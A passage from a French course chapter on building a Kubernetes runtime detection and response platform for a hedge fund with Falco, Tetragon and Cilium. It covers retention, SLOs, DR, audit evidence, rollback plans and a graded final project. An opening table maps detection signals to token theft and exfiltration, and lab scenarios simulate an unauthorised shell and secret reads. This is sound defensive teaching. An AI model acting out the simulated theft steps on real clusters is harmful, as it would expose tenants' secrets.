| **Vol de jeton** | Audit K8s `get secrets`, Tetragon lecture fichier token, Hubble appel inhabituel. | 5 min | Alerte critique si le pod n'est pas une source de service légitime. |
| **Mouvement latéral** | Hubble connexion interne nouvelle, Tetragon exec, audit RBAC. | 10 min | Évaluer la ligne de base et l'identité ; ne pas bloquer sur la seule IP. |
| **Exfiltration** | Hubble DNS/HTTP, volume sortant, Tetragon accès secrets. | 15 min | Alerte critique, confinement réseau graduel après collecte. |
| **Bruit ou test** | Même règle, pod d'exploitation connu, fenêtre de maintenance. | selon fenêtre | Exception étroite et expirante, pas suppression de règle. |

**Déduplication et sévérité.** Une même action vue par Falco et Tetragon produit deux événements bruts mais une seule alerte corrélée avec deux preuves. Utilisez une clé de déduplication stable (règle, pod UID, processus, fenêtre) et un score de risque qui combine confiance de la source, gravité de la règle, sensibilité de l'actif et comportement de l'identité. Les notifications suivent une matrice claire : critique = page immédiate et canal hors bande ; haute = ticket prioritaire ; moyenne = revue quotidienne ; basse = agrégat. Une alerte non attribuée à un propriétaire n'existe pas.

**Lecture pas à pas.** `kubectl -n falco logs ds/falco -c falco --tail=50` montre les alertes et erreurs de chargement. `kubectl -n kube-system logs ds/tetragon -c export-stdout --tail=50` vérifie les événements Tetragon. `hubble observe --namespace trading-a --last 50 -o json | jq` inspecte les champs disponibles avant normalisation. Côté OTel, surveillez les métriques `otelcol_receiver_accepted_log_records`, `otelcol_exporter_sent_log_records`, `otelcol_exporter_send_failed_log_records` et `otelcol_exporter_queue_size` (noms susceptibles de varier selon la version). Une file qui grandit avec un taux d'échec d'export non nul annonce une perte. Ne confondez pas « aucune alerte » et « aucun événement » : interrogez aussi le volume par source et le heartbeat des capteurs.

> **En production / hedge fund**
> Un pipeline de sécurité qui tombe pendant une séance de marché doit être un incident en soi. Ajoutez une alerte de perte (« dead man's switch ») sur chaque source critique, un plafond de débit par tenant, et un chemin de secours local chiffré. Les événements critiques (exec dans un pod de trading, accès secrets, changement de politique réseau) ne doivent jamais être échantillonnés à la baisse sans décision signée.

## 8.4 Rétention, coûts et conformité

La rétention se décide par **classe de données**, pas par commodité. Un événement brut, une alerte corrélée, une preuve d'incident et une métrique n'ont ni la même valeur ni le même coût.

| Classe | Contenu | Rétention indicative | Stockage | Accès |
|---|---|---|---|---|
| **Preuve d'incident** | Paquet d'incident, chronologie UTC, hashes, captures, décisions. | Selon politique légale et DORA/NIS2 ; souvent plusieurs années. | Archive immuable (WORM) + copie hors site. | Restreint : sécurité, juridique, direction des risques. |
| **Alertes et cas SIEM** | Alertes corrélées, statut, assignation, clôture. | 1 à 3 ans selon obligation. | SIEM chaud puis archive. | Équipe sécurité, audit. |
| **Événements runtime critiques** | Exec suspects, accès secrets, refus réseau, changements de politique. | 90 jours à 1 an. | Chaud 7 à 30 jours, froid ensuite. | Sécurité et tenant concerné, vue filtrée. |
| **Événements runtime volumineux** | Flux réseau, appels systèmes banaux, métriques. | 7 à 30 jours. | Agrégats et échantillons, pas le brut exhaustif. | Exploitation et performance. |
| **Métriques et SLO** | Débit, pertes, latence, coût. | 13 mois pour la saisonnalité. | Prometheus/TSDB avec rétention et downsampling. | Plateforme, SRE, sécurité. |

**Estimation de coût.** Volume brut journalier = débit d'événements/s × taille moyenne × 86 400. Exemple : 5 000 événements/s × 800 octets ≈ 345 Go/jour avant indexation et réplication. Avec 3× de réplication et 30 jours chauds, le stockage explose vite ; la bonne réponse n'est pas seulement d'acheter du disque, mais de **filtrer au bon endroit** (noyau, règle, collecteur), d'agréger, de séparer les classes et d'archiver compressé. Chiffrez aussi le CPU, la bande passante, les licences SIEM et le temps d'investigation. Un événement sans propriétaire ni requête d'usage est un coût pur.

```text
cout mensuel = (volume_ingere_Go_j x prix_Go_ingestion
               + volume_stocke_Go x prix_Go_mois x duree_mois
               + requetes/CPU SIEM
               + egress/archive/restauration)
```

**Leviers d'optimisation.** Filtrer les sources bruyantes dans le noyau ou l'agent, agréger les événements répétitifs, réduire la rétention chaude des événements volumineux, utiliser une rétention froide compressée, échantillonner uniquement les événements non critiques avec accord écrit, et supprimer les règles qui ne produisent jamais d'action. À l'inverse, ne coupez jamais la collecte des sources critiques pour tenir un budget : c'est un risque, pas une économie.

**Conformité.** Pour DORA et NIS2, documentez la finalité de chaque collecte, la base légale, la durée, les accès, les sous-traitants, les transferts, les mesures d'intégrité et les procédures de restauration. Pour les données personnelles (identifiants utilisateurs, adresses, contenu de commande), appliquez minimisation, redaction et durée. La conformité ne se décrète pas dans un tableau : elle se prouve par des captures de configuration, des journaux d'accès, des tests de restauration et des revues périodiques. Faites valider les durées par le juridique et la conformité de votre institution avant tout engagement contractuel.

> **Erreur de débutant**
> Activer l'export exhaustif de tous les événements vers le SIEM « pour ne rien manquer », puis découvrir une facture ingérable et désactiver des sources la veille d'un audit. La rétention et le budget se conçoivent avec la valeur de détection, des classes de données, des indicateurs de perte et une revue mensuelle.

## 8.5 SLO, métriques et exploitation

Un SLO de sécurité mesure ce que le métier attend : **détecter, alerter et prouver**. Il ne remplace pas les SLO applicatifs, mais il doit être visible dans le même comité de risque. Chaque SLO a une fenêtre, une source de mesure, un propriétaire et une action si le budget d'erreur est consommé.

| SLO | SLI (mesure) | Cible indicative | Réponse si budget épuisé |
|---|---|---|---|
| **Disponibilité de collecte** | Fraction du temps où chaque source critique livre des événements (heartbeat). | 99,9 % par mois. | Page, mode dégradé local, revue de capacité. |
| **Perte d'événements critiques** | Événements reçus / événements émis sur un canari ou compteur noyau. | Perte < 0,01 %, alerte sur toute perte. | Réduire ports/filtres, augmenter capacité, geler les règles non critiques. |
| **Latence de détection** | Temps entre événement et alerte disponible dans le SIEM, p99. | < 60 s pour critique, < 5 min pour haute. | Investiguer backlog, file, export, indexation. |
| **Latence de notification** | Temps entre alerte et page/ticket, p99. | < 2 min pour critique. | Vérifier routage, intégrations, canal hors bande. |
| **Fraîcheur des politiques** | Temps entre commit approuvé et application effective. | < 15 min en production. | Alerter sur dérive, corriger le contrôleur GitOps. |
| **Faux positifs** | Part des alertes haute gravité classées faux positifs. | < 20 % et tendance stable. | Tuning ciblé, exception étroite, revue des règles. |
| **Disponibilité du SIEM** | Requêtes et ingestion disponibles. | 99,9 % sur les heures de marché. | Bascule, cache local, communication. |

**Métriques d'exploitation.** Surveillez par nœud et par tenant : CPU/mémoire des agents, événements/s, drops/pertes, occupation du ring buffer et de la file OTel, latence d'export, taux d'erreur d'export, espace disque de la file locale, erreurs de chargement BPF, nombre de règles/politiques chargées, dérive GitOps, âge de la dernière preuve de test. Ajoutez une métrique de **couverture** : nœuds avec agent prêt / nœuds attendus, workloads couverts par une politique réseau / workloads totaux, namespaces avec règle Falco active / namespaces totaux.

```promql
# Exemple illustratif : adapter les noms de metriques a votre installation
sum(rate(falco_events_total[5m])) by (namespace)
sum(rate(falco_events_dropped_total[5m])) by (node)
sum(otelcol_exporter_send_failed_log_records[5m]) by (exporter)
kube_daemonset_status_number_ready{daemonset="falco"} / kube_daemonset_status_desired_number_scheduled{daemonset="falco"}
```

**Lecture pas à pas.** Les noms de métriques varient selon les versions et les exporters ; vérifiez `/metrics` avant d'écrire une alerte. Les deux premiers calculent débit et pertes par périmètre : une perte non nulle sur une source critique déclenche une alerte, pas seulement un graphique. Le troisième détecte un export qui échoue ; le quatrième une couverture incomplète. Un ratio de couverture à 90 % signifie que 10 % des nœuds ou des cibles sont aveugles, même si tous les dashboards applicatifs sont verts. Piège : une alerte sur `rate(...)` peut rater un événement unique ; complétez par un compteur cumulatif et des seuils adaptés aux faibles volumes.

**Tableaux de bord.** Un tableau de bord « direction » montre SLO, budget, couverture et coût ; un tableau « plateforme » montre agents, drops, files, CPU, versions et dérives ; un tableau « SOC » montre volumes, alertes par règle/tenant, temps de triage et faux positifs. Chaque alerte opérationnelle doit être actionnable et référencer un runbook. Une alerte qui ne change jamais de statut ou que tout le monde ignore est du bruit à supprimer.

## 8.6 HA, DR et montée de version

La haute disponibilité s'applique à **chaque étage** : capteurs, collecte, passerelle, SIEM, métriques et plan de contrôle GitOps. Un SIEM disponible avec des collecteurs en panne ne voit rien ; des collecteurs disponibles avec un SIEM saturé ne stocke rien ; un plan de contrôle indisponible ne peut pas corriger une règle dangereuse.

| Étage | Mode HA | Point de défaillance | RPO/RTO indicatifs |
|---|---|---|---|
| **Capteurs par nœud** | DaemonSet, redémarrage automatique, sondes eBPF rechargées. | Nœud perdu, noyau incompatible, agent en CrashLoop. | RPO événements local : proche de 0 si file locale ; RTO : recréation du pod. |
| **Collecteurs** | DaemonSet + file disque locale + passerelle multi-réplique. | Saturation disque/mémoire, perte d'un nœud. | RPO selon flush disque (secondes/minutes) ; RTO minutes. |
| **Passerelle OTel** | Plusieurs répliques, équilibrage, backpressure, zone-aware. | Surcharge, panne d'une zone. | RPO : file amont ; RTO : minutes. |
| **SIEM / lac** | Cluster multi-nœuds, réplication, stockage objet versionné. | Corruption d'index, perte de zone. | RPO : selon réplication (minutes) ; RTO : heures à valider. |
| **GitOps** | Dépôt répliqué, contrôleur en HA, sauvegarde des secrets. | Perte du contrôleur ou du dépôt. | RPO : commits répliqués ; RTO : heures. |
| **Métriques** | Prometheus HA ou répliqué + stockage distant. | Perte de la TSDB locale. | RPO : selon stockage distant ; RTO : minutes/heures. |

**Sauvegardes et restauration.** Sauvegardez le dépôt GitOps et ses secrets (chiffrés, hors du cluster), les configurations des contrôleurs, les tableaux de bord, les règles, les exports de politiques et les preuves d'incident. Sauvegarder une politique Kubernetes ne suffit pas si elle n'est pas accompagnée de la version des CRD, de la chart et du noyau cible. Testez la restauration **régulièrement** dans un environnement isolé : une sauvegarde jamais restaurée n'est qu'une hypothèse. Vérifiez que les preuves restaurées restent lisibles, horodatées UTC et hashées.

**Scénarios de DR à rejouer.** Perte d'un nœud de trading, panne d'une zone, saturation du SIEM, corruption d'un index, suppression accidentelle d'un namespace, politique Cilium bloquant tout le cluster, montée de version Falco/Tetragon incompatible avec le noyau, perte du contrôleur GitOps. Pour chacun : détection, décision, contournement, restauration, validation fonctionnelle, communication et post-mortem.

**Montée de version.** Épinglez les versions des charts et des images, lisez les notes de version pour les changements de CRD, de driver eBPF et de format d'événement, testez sur un cluster de lab avec le noyau cible, puis déployez en canari par nœud ou par tenant. Prévoyez un plan de retour arrière avant de toucher la production.

```bash
helm history falco -n falco
kubectl -n falco rollout status ds/falco --timeout=120s
helm history tetragon -n kube-system
kubectl -n kube-system rollout status ds/tetragon --timeout=120s
helm history cilium -n kube-system
kubectl -n kube-system get pods -l k8s-app=cilium -o wide
```

**Lecture pas à pas.** `helm history` montre les révisions et permet de choisir une version antérieure. `rollout status` vérifie que le DaemonSet converge sans boucle de redémarrage ; un rollout « vert » ne prouve pas que les programmes eBPF sont attachés ni que les événements arrivent. Croisez avec `kubectl get pods -o wide`, les logs de démarrage, les métriques de drops et un test positif/négatif sur le canari. `cilium` est souvent déployé avec Helm ou Cilium CLI ; adaptez la commande à votre installation. Un rollback de chart peut être insuffisant si une migration de CRD ou de données a eu lieu : lisez les notes de version et prévoyez la restauration de la configuration, pas seulement de l'image.

> **En production / hedge fund**
> Définissez des RTO/RPO par criticité et faites-les valider par la direction des risques. Maintenez un mode dégradé : file locale chiffrée, journalisation minimale, alerte de perte et canal de communication hors bande. Pendant les heures de marché, les changements de plateforme de sécurité suivent une fenêtre de gel ou une procédure de changement d'urgence testée. Un exercice de DR annuel sans mesure du temps réel de reprise n'est pas une preuve.

## 8.7 Menaces, angles morts et limites

| Menace | Impact | Contre-mesure | Limite résiduelle |
|---|---|---|---|
| **Attaquant privilégié sur un nœud** | Désactive agents, lit secrets, contourne eBPF, attaque noyau. | Nœuds dédiés, admission stricte, moindre privilège, durcissement, détection d'arrêt d'agent, isolation des tenants. | Un attaquant root/noyau peut rester invisible à un capteur hébergé sur le même hôte. |
| **Attaquant dans un conteneur** | Exec suspect, vol de jeton, mouvement latéral, exfiltration. | Falco, Tetragon, Cilium, audit K8s, corrélation, confinement gradué. | Les actions légitimes et les faux positifs exigent une ligne de base. |
| **Événements perdus ou retardés** | Fausse assurance, chronologie incomplète. | Compteurs de drops, heartbeats, files locales, tests de charge, SLO de perte. | Les buffers sont finis et les pannes peuvent être simultanées. |
| **Données sensibles dans les journaux** | Fuite de secrets ou de données clients. | Redaction ciblée, minimisation, chiffrement, accès restreint, rétention courte. | Une redaction trop agressive détruit la preuve ; il faut tester les deux côtés. |
| **Chaîne d'approvisionnement** | Image ou chart compromise, politique malveillante. | Signatures, SBOM, dépôt protégé, revue, versions épinglées, admission. | La compromission d'un mainteneur ou d'une clé de signature reste possible. |
| **Dérive de configuration** | Politique silencieusement désactivée ou élargie. | GitOps, `selfHeal`, alertes de dérive, revue des exceptions, contrôle d'accès au cluster. | Un accès break-glass légitime peut créer une fenêtre de dérive. |
| **Abus de privilèges internes** | Modifications non autorisées, accès aux données d'un autre tenant. | RBAC étroit, séparation des rôles, journal d'audit, double validation, revue trimestrielle. | Les comptes de service partagés restent un risque si mal gouvernés. |
| **Saturation ou coût** | Perte de collecte, page d'astreinte, budget dépassé. | Filtres, agrégation, quotas, backpressure, SLO et revue de coût. | Une menace de déni de service peut précéder l'incident. |

**Ce que la plateforme ne voit pas.** Un flux chiffré de bout en bout sans terminaison TLS n'est pas lisible en L7 ; seul le flux L3/L4, le DNS et les métadonnées sont visibles. Les conteneurs éphémères peuvent disparaître avant l'investigation : la collecte doit être continue et les preuves archivées. Les charges hors Kubernetes, les postes de travail, les services managés et les systèmes non Linux échappent aux sondes eBPF ; ils exigent d'autres sources. Un noyau non supporté, un BTF absent ou une politique trop étroite crée un angle mort qu'il faut documenter, pas masquer.

**Modèle de menace du projet.** Livrez une matrice menaces × actifs × contrôles × preuves × risques résiduels, avec un propriétaire et une décision d'acceptation. Les menaces à traiter en priorité pour un hedge fund sont : vol de clé ou de jeton, exfiltration de données de marché ou clients, compromission d'un moteur d'ordres, modification non autorisée d'une politique de sécurité, désactivation d'un capteur et accès d'un tenant aux données d'un autre tenant.

> **À savoir expliquer**
> Pourquoi un namespace ne suffit pas à isoler deux tenants ; comment le pipeline garantit l'unicité et la traçabilité d'une alerte ; pourquoi la rétention est une décision de risque et de coût ; comment un SLO de perte d'événements complète un SLO de disponibilité ; et pourquoi un capteur sur l'hôte compromis ne peut pas être la seule preuve.

## 8.8 Preuves d'audit pour un hedge fund

Un audit ne demande pas « avez-vous un outil ? » mais « montrez-moi que le contrôle a fonctionné pendant la période, sur les systèmes concernés, et que vous pouvez le prouver ». Le dossier de preuves doit être **complet, horodaté UTC, hashé, à accès restreint, conservé selon la politique et restaurable**.

| Contrôle attendu | Preuve à produire | Source | Fréquence |
|---|---|---|---|
| Inventaire et couverture des actifs | Liste des clusters/nœuds/workloads, agents prêts, politiques appliquées, écarts justifiés. | CMDB/Kubernetes/GitOps | Mensuelle et sur changement. |
| Politique réseau et isolation | Politiques versionnées, tests positif/négatif, verdicts Hubble de refus, revue des exceptions. | Git, CI, Hubble | À chaque changement et trimestrielle. |
| Détection runtime | Règles Falco/Tetragon versionnées, tests positifs/négatifs, alertes réelles, taux de faux positifs. | Git, logs, SIEM | À chaque changement et mensuelle. |
| Réponse à incident | Cas, chronologie UTC, décisions, actions de confinement, communication, post-mortem. | SIEM, journal d'incident, preuves | Par incident et test annuel. |
| Maîtrise des changements | PR approuvées, tests CI, historique GitOps, déploiement canari et rollback. | Git, CI, Argo/Helm | À chaque changement. |
| Intégrité et disponibilité des journaux | Hashes, stockage immuable, contrôle d'accès, tests de restauration, SLO et pertes. | Journal d'audit, object store, Prometheus | Mensuelle et sur test de DR. |
| Gestion des accès | Revue des rôles, MFA, comptes de service, accès break-glass journalisés. | IAM, audit K8s, SIEM | Trimestrielle. |
| Preuves de formation et d'exercice | Participants, scénarios, résultats, actions correctives. | SIRH/registre, rapports de test | Annuelle et à chaque exercice. |

**Chaîne de preuve.** Pour chaque paquet : source, commande ou export, heure UTC, opérateur, hash SHA-256, taille, emplacement d'archive, niveau d'accès et durée de conservation. Les preuves sont écrites dans un stockage immuable ou versionné ; toute copie de travail est identifiée. Les secrets, jetons et données clients sont redacts avant diffusion, mais l'original reste conservé sous contrôle d'accès. Un manifeste de preuve peut ressembler à ceci :

```yaml
incident_id: INC-2026-014
period_utc: "2026-03-01/2026-03-31"
tenant: trading-a
controls:
  - id: runtime-detection
    evidence: evidence/falco-alerts-2026-03.jsonl
    sha256: "remplacer-par-le-hash-calcule"
    source: siem-export
    collected_by: soc-oncall
    collected_at_utc: "2026-04-01T08:12:00Z"
    access: restricted-security
  - id: network-isolation
    evidence: evidence/hubble-dropped-2026-03.jsonl
    sha256: "remplacer-par-le-hash-calcule"
    source: hubble-export
    collected_by: platform-oncall
    collected_at_utc: "2026-04-01T08:20:00Z"
    access: restricted-security
```

```bash
find evidence -type f -print0 | sort -z | xargs -0 sha256sum > evidence/SHA256SUMS
date -u +%Y-%m-%dT%H:%M:%SZ > evidence/collecte_utc.txt
wc -c evidence/* >> evidence/collecte_utc.txt
```

**Lecture pas à pas.** `sha256sum` produit une empreinte vérifiable de chaque fichier ; le manifeste doit être lui-même conservé et idéalement signé. L'horodatage UTC fixe le moment de la collecte, pas le moment de l'événement. La taille aide à détecter une troncature. Vérifiez périodiquement l'intégrité par `sha256sum -c evidence/SHA256SUMS`, et testez la restauration depuis l'archive, pas seulement la lecture du fichier courant. Piège : un export SIEM tronqué ou filtré par la requête de recherche ne remplace pas l'export complet de la période ; documentez la requête et le périmètre.

**DORA/NIS2 et revue de risque.** Reliez chaque contrôle à une exigence ou à un risque interne, sans confondre conformité et sécurité : un contrôle documenté mais non testé ne réduit pas le risque. Préparez un dossier de restitution par exercice ou par trimestre, avec les écarts, les risques acceptés, les actions et leurs échéances. Le comité de risque doit pouvoir lire en une page : couverture, SLO, incidents, pertes, coûts, exceptions et décisions en attente.

## 8.9 Plan de déploiement, rollout et rollback

Le déploiement se fait par **paliers réversibles**, avec des critères de sortie mesurés et un propriétaire par étape. L'ordre recommandé est : observabilité réseau, capteurs en observation seule, corrélation et SIEM, puis confinement et enforcement progressif.

| Phase | Périmètre | Actions | Critères de sortie | Retour arrière |
|---|---|---|---|---|
| **0. Préparation** | Lab + préproduction | Noyaux/BTF, capacités, versions, sauvegardes, runbooks, tests de charge, matrice de tenants. | Tous les prérequis validés, budget capacité et coût approuvé. | Aucun changement en production. |
| **1. Piliers** | Cluster pilote | Cilium + Hubble, RBAC/admission, OTel, SIEM branché, dashboards et alertes de perte. | Flux et refus prouvés, aucun flux légitime coupé, pertes nulles sur sources critiques. | Suppression des politiques réseau en observation, retour à la politique par défaut. |
| **2. Observation** | 1 tenant, 1 nœud canari | Falco et Tetragon en `Post`/alerte seule, règles critiques et tests positifs/négatifs. | Détections attendues, faux positifs qualifiés, CPU/p99 dans le budget. | Désactivation des règles ajoutées, retour à la révision précédente. |
| **3. Corrélation** | Tenant pilote | Normalisation, enrichissement, règles de corrélation, routage, cas et astreinte. | Latence de détection et de notification dans le SLO, déduplication prouvée. | Désactivation des règles de corrélation, conservation des alertes brutes. |
| **4. Généralisation** | Tous tenants, vagues | Extension par namespace/pool, revue des exceptions, montée en charge. | Couverture complète, SLO tenus, coût dans l'enveloppe, aucun incident majeur. | Retrait vague par vague, gel des règles non validées. |
| **5. Enforcement** | Périmètre étroit revu | `Sigkill`/`Override` ou quarantaine Cilium uniquement sur cas validés, double validation. | Tests d'enforcement, rollback testé, preuves et runbooks à jour. | Désactivation immédiate de l'action, retour en observation. |
| **6. Exploitation** | Production | Revues périodiques, exercices, tuning, gestion des exceptions, DR. | SLO et audit revus, actions suivies, risques résiduels acceptés. | Procédure d'incident et de changement standard. |

**Ordre et dépendances.** Installez d'abord les capacités de preuve et de mesure (Cilium/Hubble, OTel, métriques, sauvegardes) avant d'activer des blocages. Les politiques réseau en allow-list doivent être testées en mode observation ou sur un namespace canari avant généralisation. Tetragon et Falco peuvent fonctionner en parallèle ; évitez d'activer deux actions d'enforcement sur le même événement sans coordination. Les règles de corrélation ne doivent pas dépendre d'une seule source sans chemin de repli.

**Critères de rollback.** Prévoyez des déclencheurs objectifs : perte d'événements critique, dépassement du budget de latence ou de CPU, flux métier coupé, erreur de chargement BPF, augmentation incontrôlée des faux positifs, corruption d'événements ou dépendance SIEM indisponible. Le rollback se décide vite et se documente : qui décide, comment, en combien de minutes, quelles preuves conserver. Un retour arrière de politique ne doit pas effacer les journaux déjà collectés : archivez les événements avant de désactiver une source.

```bash
helm history falco -n falco
helm rollback falco 3 -n falco
kubectl -n falco rollout status ds/falco --timeout=120s

kubectl get cnp -A -o yaml > /tmp/cnp-avant-rollback.yaml
kubectl delete cnp quarantine-trading-a -n trading-a --ignore-not-found

# Si Argo CD est utilise
argocd app history policies-prod
argocd app rollback policies-prod 12
argocd app diff policies-prod
```

**Lecture pas à pas.** `helm history` identifie la révision saine ; `helm rollback` restaure les manifests mais vérifiez toujours le DaemonSet et les événements après coup. Conserver les politiques réseau dans un fichier avant modification facilite la comparaison et la restauration. `argocd app rollback` revient à une révision GitOps ; `argocd app diff` montre l'écart restant. Piège : un rollback GitOps peut être annulé par une synchronisation automatique si le commit courant n'est pas corrigé dans le dépôt (« revert » du commit fautif). Testez le rollback en lab et chronométrez-le ; un plan non chronométré n'est pas un plan.

> **En production / hedge fund**
> Planifiez les changements hors séance ou dans une fenêtre validée par le trading, avec un canari sur un nœud non critique. Prévenez le SOC, la plateforme et le trading ; gardez un canal hors bande et un journal de décision UTC. Le rollback est autorisé sans réunion supplémentaire dès qu'un critère objectif est franchi ; la décision est ensuite revue. Ne laissez jamais un enforcement actif sans preuve de test de désactivation.

## 8.10 Énoncé du projet final — Plateforme de détection et réponse

**Contexte.** Une société de gestion multi-stratégies exploite des charges Kubernetes contenant des moteurs de marché, des services de données et des outils de recherche. Elle veut une plateforme runtime commune, isolée par entité, capable de détecter et de contenir une compromission en quelques minutes, de tenir un budget de performance sur les nœuds de trading et de produire des preuves d'audit. Le projet final évalue votre capacité à **concevoir, implémenter et prouver** cette plateforme ; il réutilise les briques des TP 1 à 6 et ne constitue pas un TP supplémentaire.

**Périmètre et contraintes.** Travail individuel ou en binôme, durée indicative 12 à 16 heures hors cours, restitution écrite et démonstration de 10 minutes. Environnement : cluster kind (2 à 3 nœuds) ou lab jetable équivalent, deux tenants (`trading-a`, `research-b`), SIEM local ou stockage d'événements + moteur de recherche simple accepté si les fonctions de corrélation, rétention et preuve sont démontrées. Aucune donnée réelle, aucun secret réel, aucune action destructive hors du cluster de lab. Les versions des composants sont épinglées et documentées.

### Livrables attendus

| Livrable | Contenu minimal | Format |
|---|---|---|
| **L1 — Dossier d'architecture** | Schéma multi-tenant, composants, flux de données, frontières de confiance, modèle de menace, limites, décisions et alternatives écartées. | Markdown/PDF, 4 à 6 pages, schémas ASCII ou images versionnées. |
| **L2 — Dépôt GitOps** | Politiques Cilium, Tetragon, Falco, RBAC/admission, configuration OTel, dashboards, tests et documentation de déploiement. | Dépôt ou archive contenant l'historique des commits. |
| **L3 — Plateforme exécutable** | Déploiement reproductible en une commande documentée, deux tenants isolés, capteurs opérationnels, pipeline vers SIEM/stockage. | Scripts + README + sortie de validation. |
| **L4 — Détection et corrélation** | Au moins trois scénarios de détection multi-sources, règles versionnées, alertes dédupliquées, routage et sévérité. | Règles + captures d'alertes + rapport. |
| **L5 — Réponse et preuves** | Runbooks, scénario d'incident rejoué, chronologie UTC, confinement gradué, collecte hashée et dossier d'audit. | Rapport d'incident + manifeste des preuves. |
| **L6 — Exploitation** | SLO, métriques de perte/couverture/coût, estimation de rétention, plan HA/DR, plan de rollout/rollback testé. | Tableau de bord ou captures + document. |
| **L7 — Soutenance** | Démonstration de 10 minutes : isolation, détection, corrélation, preuve, rollback ; questions du jury. | Slides et démonstration. |

### Architecture attendue

```text
  +------------------- GitOps (source de verite) -------------------+
  | policies/ tests/ observability/ runbooks/  --> CI + approbation  |
  +-------------------------------+----------------------------------+
                                  | reconciliation
  +-------------------------------v----------------------------------+
  | Cluster kind / lab         tenant=trading-a  tenant=research-b    |
  |   Cilium + Hubble        (isolation, verdicts, flux)             |
  |   Tetragon + Falco       (processus, fichiers, reseau, regles)    |
  |   OTel Collector local   (redaction, batch, file de secours)      |
  +-------------------------------+----------------------------------+
                                  | OTLP/HTTP (TLS ou tunnel lab)
  +-------------------------------v----------------------------------+
  | Passerelle / SIEM local       | Prometheus / metriques SLO        |
  | correlation, cas, rétention   | drops, latence, couverture, cout  |
  +-------------------------------+----------------------------------+
                                  |
  +-------------------------------v----------------------------------+
  | Stockage de preuves hashées   | Runbooks + journal de decision    |
  +------------------------------------------------------------------+
```

L'architecture doit montrer **où sont appliquées** les politiques, **où sont stockées** les données, **qui peut y accéder**, **comment un tenant est isolé**, **comment les preuves sont protégées** et **comment le rollback est déclenché**. Une architecture uniquement théorique sans implémentation ni preuve est refusée.

### Scénarios de test obligatoires

| # | Scénario | Attendu | Preuve attendue |
|---|---|---|---|
| **S1** | Isolation de tenants | Un pod de `trading-a` ne peut pas joindre un Service de `research-b` ; le flux légitime intra-tenant fonctionne. | Politique versionnée, test positif et négatif, verdict Hubble `DROPPED`. |
| **S2** | Détection processus suspect | Un shell ou binaire non autorisé dans un pod déclenche Falco et/ou Tetragon en observation. | Événements horodatés UTC, règle et sélecteur étroits, test négatif sur un cas légitime. |
| **S3** | Accès à un secret et corrélation | Lecture d'un jeton ou d'un secret dans le mauvais pod corrélée avec audit K8s et flux réseau ; une alerte priorisée, pas deux doublons. | Alertes brutes + alerte corrélée dédupliquée, clés pod UID/exec_id/fenêtre UTC. |
| **S4** | Confinement sans destruction | Le pod suspect reste `Running`, le réseau est isolé, `curl` échoue et la preuve de refus est exportée. | Politique de quarantaine, verdict Hubble, fichiers collectés et hashés avant action. |
| **S5** | Perte et reprise de collecte | Une rafale ou l'arrêt du SIEM ne provoque pas de perte silencieuse ; reprise de l'export et compteurs visibles. | Injection de charge, métriques de drops/file, alerte de perte ou de reprise. |
| **S6** | Dérive et rollback | Une modification manuelle d'une politique est détectée ou corrigée ; un retour à la révision précédente est chronométré et validé. | Alerte ou historique de dérive, diff GitOps, preuve de rollback et test après retour. |
| **S7** | Accès et preuve d'audit | Un compte non autorisé ne peut pas lire les preuves ; un auditeur accède au dossier, vérifie les hashes et restaure un échantillon. | Journal d'accès, manifeste de preuves, `sha256sum -c` réussi. |
| **S8** | Menace hors périmètre | Un scenario non couvert (flux chiffré de bout en bout, nœud compromis ou charge hors cluster) est identifié avec un angle mort et une mitigation. | Analyse de limite dans le dossier de menace, pas de fausse promesse. |

### Barème et critères d'évaluation

| Axe | Points | Critères de réussite | Signaux d'échec |
|---|---|---|---|
| **Architecture et multi-tenant** | 15 | Schéma complet, frontières de confiance, isolation démontrée, données par tenant, pas de promesse irréaliste. | Un seul namespace par tenant présenté comme isolation complète ; pas de modèle de menace. |
| **Politiques as code et GitOps** | 15 | Tout est versionné, revu, testé ; pas de secret en clair ; dérive et rollback démontrés. | Commandes manuelles non reproductibles ; politiques sans tests ; exceptions permanentes. |
| **Pipeline et corrélation** | 15 | Normalisation UTC, redaction, déduplication, enrichissement, sévérité et routage documentés ; schéma testé. | Empilement d'outils sans corrélation ; doublons comptés comme confirmations ; noms de pods utilisés comme clés. |
| **Détection, réponse et preuves** | 20 | Scénarios S2 à S4 fonctionnels, collecte avant destruction, confinement gradué, runbook, hashes et chronologie UTC. | Suppression du pod avant collecte ; confinement non prouvé ; preuves sans source ni hash. |
| **SLO, performance et coût** | 10 | SLO mesurés, métriques de pertes/couverture, budget CPU/latence, estimation de coût et rétention argumentée. | Aucune mesure de perte ; coût non chiffré ; rétention illimitée ou non justifiée. |
| **HA, DR, menaces et limites** | 10 | Scénarios de panne, RPO/RTO, sauvegarde/restauration testée, limites et risques résiduels expliqués. | « Kubernetes est HA » sans preuve ; angles morts ignorés. |
| **Soutenance et démonstration** | 10 | Démonstration claire, reproductible, réponses précises, propriétaire et prochaine étape identifiés. | Démonstration dépendant de l'état caché du cluster ; aucune preuve en direct. |
| **Documentation et reproductibilité** | 5 | Un tiers relance le lab, lit les résultats et retrouve les preuves ; nettoyage documenté. | README incomplet ; versions non épinglées ; ressources orphelines. |
| **Total** | **100** | **Seuil de validation : 70/100**, avec les axes « détection, réponse et preuves » et « architecture/multi-tenant » réussis. | Note inférieure au seuil ou absence de scénario de preuve. |

**Critères transverses.** Le jury valorise la clarté des décisions et la capacité à dire ce que la plateforme **ne couvre pas**. Aucun point n'est accordé pour un outil installé sans test ni preuve. Une démonstration qui détruit des preuves, partage des secrets ou applique un enforcement sans ciblage étroit peut entraîner l'invalidation du projet. Le rendu final précise le rôle de chacun en binôme et la répartition des contributions.

## 8.11 Quiz

1. Pourquoi un namespace Kubernetes ne constitue-t-il pas à lui seul une frontière de sécurité multi-tenant, et quelles couches complètent l'isolation ?
2. Comment garantissez-vous qu'une alerte Falco et un événement Tetragon portant sur la même action ne sont pas comptés comme deux faits indépendants dans le SIEM ?
3. Quels critères vous conduisent à conserver un événement 7 jours, 1 an ou plusieurs années, et comment justifiez-vous le coût correspondant ?
4. Proposez trois SLO mesurables pour la plateforme et indiquez ce qui déclenche une action si leur budget d'erreur est consommé.
5. Décrivez un plan de rollback en cas de politique Cilium coupant un flux légitime en production, en précisant les preuves à conserver et le délai cible.

<details><summary>Réponses</summary>

